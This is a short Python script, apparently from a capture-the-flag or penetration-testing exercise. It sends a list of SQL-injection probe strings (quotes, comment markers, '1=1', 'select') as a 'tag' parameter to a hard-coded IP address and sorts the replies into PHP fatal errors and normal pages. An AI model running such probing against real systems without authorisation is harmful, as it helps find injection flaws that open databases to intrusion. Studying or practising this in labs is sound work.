# -*- coding: utf-8 -*-
import requests, urllib3, re
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})


def probe(tag):
    r = S.get(BASE + "/", params={"tag": tag}, timeout=20)
    body = r.text
    if "Fatal error" in body:
        m = re.search(r"Uncaught (\w+): (.*?) in /app", body, re.S)
        msg = " ".join(m.group(0).split()) if m else " ".join(body.split())[:150]
        head = " ".join(body.split())[:200]
        return "ERR", msg
    # valid page: count post titles
    titles = re.findall(r'<h2[^>]*>(.*?)</h2>', body, re.S)
    titles = [" ".join(x.split())[:50] for x in titles]
    return "OK", "len=%d titles=%s" % (len(body), titles[:8])


vals = ["", " ", "1", "0", "a", "php", "p", "x y", "and", "or", "select", "1=1",
        "'", "''", '"', "`", "%", "_", "-", "--", "#", "/*", "*", "(", ")",
        "'||'", "\\", ";", ",", "1--", "1 /*", "sqlite", "Posts", "posts"]
for v in vals:
    st, info = probe(v)
    print("%-10r %-4s %s" % (v, st, info))
